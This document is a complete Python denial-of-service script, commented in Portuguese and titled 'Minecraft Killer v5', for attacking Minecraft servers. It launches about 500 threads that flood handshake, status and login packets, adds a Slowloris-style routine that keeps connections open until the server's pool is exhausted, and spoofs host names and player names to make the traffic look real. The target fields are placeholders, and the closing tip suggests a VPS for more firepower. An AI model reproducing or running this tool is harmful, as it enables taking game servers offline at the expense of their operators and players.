"""
Minecraft Killer v5 - Ataque de aplicação Minecraft
Foca em gastar CPU/memória do servidor, não banda
"""
import socket, struct, random, string, threading, time, sys

TARGET = "IP DO SERVIDOR"
PORT = PORTA DO SERVIDOR

def vi(v):
    out = bytearray()
    while True:
        if v & ~0x7F == 0:
            out.append(v)
            return bytes(out)
        out.append((v & 0x7F) | 0x80)
        v >>= 7

# Nomes de jogadores reais (força servidor a processar login autêntico)
REAL_NAMES = [
    "Steve", "Alex", "Notch", "Herobrine", "Technoblade",
    "Dream", "GeorgeNotFound", "Sapnap", "TommyInnit", "Tubbo",
    "Philza", "WilburSoot", "Niki", "Ranboo", "Fundy",
    "Jschlatt", "Quackity", "KarlJacobs", "Skeppy", "BadBoyHalo",
    "Punz", "FoolishGamers", "Eret", "JackManifold", "ConnorEatsPants"
]

# Hosts falsos que parecem reais
FAKE_HOSTS = [
    "localhost", "127.0.0.1", "mc.example.com",
    "hypixel.net", "cubecraft.net", "mineplex.com",
    "connect.nexawarmc.blackhosting.com.br",
    "play.nexawarmc.blackhosting.com.br"
]

def mc_handshake():
    """Handshake Minecraft completo - gasta CPU do servidor"""
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.5)
            s.connect((TARGET, PORT))

            # Handshake packet (protocolo 47 = 1.8.x)
            host = random.choice(FAKE_HOSTS)
            pk = bytearray([0x00])
            pk.extend(vi(47))
            pk.extend(vi(len(host)))
            pk.extend(host.encode())
            pk.extend(struct.pack('>H', PORT))
            pk.extend(vi(2))  # Next state: login
            s.send(vi(len(pk)) + bytes(pk))

            # Login packet
            nm = random.choice(REAL_NAMES) + str(random.randint(1, 999))
            pk2 = bytearray([0x00])
            pk2.extend(vi(len(nm)))
            pk2.extend(nm.encode())
            s.send(vi(len(pk2)) + bytes(pk2))

            # Tenta ler resposta (servidor processa e envia dados)
            try:
                length = s.recv(1)
                if length:
                    more = s.recv(1024)
            except:
                pass
            s.close()
        except:
            pass

def mc_ping_request():
    """Ping request legítimo - servidor responde com dados completos"""
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((TARGET, PORT))

            # Handshake packet - next state: status (1)
            host = random.choice(FAKE_HOSTS)
            pk = bytearray([0x00])
            pk.extend(vi(47))
            pk.extend(vi(len(host)))
            pk.extend(host.encode())
            pk.extend(struct.pack('>H', PORT))
            pk.extend(vi(1))  # Next state: status
            s.send(vi(len(pk)) + bytes(pk))

            # Request packet (0x00)
            s.send(b'\x01\x00')

            # Servidor processa e envia resposta JSON completa
            try:
                s.recv(4096)
            except:
                pass
            s.close()
        except:
            pass

def mc_full_login():
    """Tenta login completo - servidor gasta CPU validando"""
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((TARGET, PORT))

            host = random.choice(FAKE_HOSTS)
            pk = bytearray([0x00])
            pk.extend(vi(47))
            pk.extend(vi(len(host)))
            pk.extend(host.encode())
            pk.extend(struct.pack('>H', PORT))
            pk.extend(vi(2))
            s.send(vi(len(pk)) + bytes(pk))

            nm = ''.join(random.choices(string.ascii_letters + string.digits, k=20))
            pk2 = bytearray([0x00])
            pk2.extend(vi(len(nm)))
            pk2.extend(nm.encode())
            s.send(vi(len(pk2)) + bytes(pk2))

            # Tenta receber resposta de login (completa ou kick)
            try:
                data = s.recv(1024)
                # Se recebeu disconnect packet, o servidor já gastou CPU
                # processando a requisição e gerando a resposta
            except:
                pass
            s.close()
        except:
            pass

def async_connect_worker():
    """Conexões não-bloqueantes - mais rápidas"""
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setblocking(0)
            try:
                s.connect((TARGET, PORT))
            except BlockingIOError:
                pass

            # Manda pacote mesmo sem conectar totalmente
            host = b"127.0.0.1"
            pk = bytearray([0x00])
            pk.extend(vi(47))
            pk.extend(vi(len(host)))
            pk.extend(host)
            pk.extend(struct.pack('>H', PORT))
            pk.extend(vi(2))

            try:
                s.send(vi(len(pk)) + bytes(pk))
            except:
                pass
            s.close()
        except:
            pass

# ========== KILLER: ENFILEIRAMENTO DE QUERY ==========
# Isso força o servidor a manter conexões abertas até estourar pool

def slow_lorris_mc():
    """Slowloris modificado para Minecraft - mantém conexões abertas"""
    connections = []

    while True:
        # Mantém até 200 conexões abertas
        while len(connections) < 200:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(5)
                s.connect((TARGET, PORT))

                # Handshake só
                host = b"0.0.0.0"
                pk = bytearray([0x00])
                pk.extend(vi(47))
                pk.extend(vi(len(host)))
                pk.extend(host)
                pk.extend(struct.pack('>H', PORT))
                pk.extend(vi(2))
                s.send(vi(len(pk)) + bytes(pk))

                connections.append(s)
            except:
                break

        # Envia dados lentamente pra manter abertas
        for s in connections[:]:
            try:
                s.send(b'\x01\x00')  # keep alive
            except:
                connections.remove(s)
                s.close()

        time.sleep(1)

print("\033[91m")
print("  ╔═══════════════════════════════════════════╗")
print("  ║    Minecraft Killer v5 - Ataque Híbrido     ║")
print("  ║    Alvo: SERVIDOR QUE QUER ATACAR   ║")
print("  ╚═══════════════════════════════════════════╝")
print("\033[0m")

THREADS = 500

print(f"[+] Iniciando {THREADS} threads...")

# 60% handshake spam (gasta CPU)
for _ in range(THREADS // 2):
    threading.Thread(target=mc_handshake, daemon=True).start()

# 20% ping request (gasta CPU + banda resposta)
for _ in range(THREADS // 5):
    threading.Thread(target=mc_ping_request, daemon=True).start()

# 15% login flood
for _ in range(THREADS // 6):
    threading.Thread(target=mc_full_login, daemon=True).start()

# 10% async connect (supersônico)
for _ in range(THREADS // 10):
    threading.Thread(target=async_connect_worker, daemon=True).start()

# Slowloris (conexões mantidas abertas)
for _ in range(5):
    threading.Thread(target=slow_lorris_mc, daemon=True).start()

print(f"[+] Ataque rodando!")
print("[+] Dica: Se cair sua internet, diminua THREADS pra 100 ou use um VPS\n")

try:
    while True:
        time.sleep(60)
except KeyboardInterrupt:
    print("\n[!] Parando...")
    sys.exit(0)
~ $